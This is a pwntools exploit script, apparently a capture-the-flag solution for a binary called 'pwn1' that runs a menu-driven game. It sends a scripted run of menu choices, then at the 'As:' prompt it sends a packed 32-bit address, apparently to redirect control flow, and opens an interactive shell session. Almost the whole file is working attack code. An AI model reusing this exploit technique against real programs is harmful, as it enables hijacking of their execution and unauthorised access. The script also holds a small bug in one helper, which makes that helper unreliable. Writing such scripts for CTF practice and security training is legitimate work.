#!/usr/bin/env python3

from pwn import *

exe = ELF('pwn1', checksec=False)
# libc = ELF('', checksec=False)
context.binary = exe

info = lambda msg: log.info(msg)
s = lambda data, proc=None: proc.send(data) if proc else p.send(data)
sa = lambda msg, data, proc=None: proc.sendafter(msg, data) if proc else p.sendafter(msg, data)
sl = lambda data, proc=None: proc.sendline(data) if proc else p.sendline(data)
sla = lambda msg, data, proc=None: proc.p.sendlineafter(msg, data) if proc else p.sendlineafter(msg, data)
sn = lambda num, proc=None: proc.send(str(num).encode()) if proc else p.send(str(num).encode())
sna = lambda msg, num, proc=None: proc.sendafter(msg, str(num).encode()) if proc else p.sendafter(msg, str(num).encode())
sln = lambda num, proc=None: proc.sendline(str(num).encode()) if proc else p.sendline(str(num).encode())
slna = lambda msg, num, proc=None: proc.sendlineafter(msg, str(num).encode()) if proc else p.sendlineafter(msg, str(num).encode())
def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript='''

b*GetChoice+48
b*GetChoice+90
b*0x08049a61
b*0x08049c8d
b*0x08049b3c
b*0x080494c4
        c
        ''')
        input()


if args.REMOTE:
    p = remote('')
else:
    p = process([exe.path])
GDB()
def attack_1():
    sla(b'NeZha', b'1')
    sl(b'2')
    sl(b'2')

def attack_2():
    sla(b'NeZha', b'2')
    sl(b'2')
    sl(b'2')

attack_1()
sla(b'NeZha', b'1')
sl(b'3')
sl(b'3')
sl(b'2')
sl(b'3')
sl(b'3')
sl(b'2')
sl(b'3')
sl(b'3')
sl(b'2')
sl(b'3')
sl(b'3')
GDB()
sl(b'2')

pl = p32(0x08049CB8)
sla(b'As:', pl)

p.interactive()
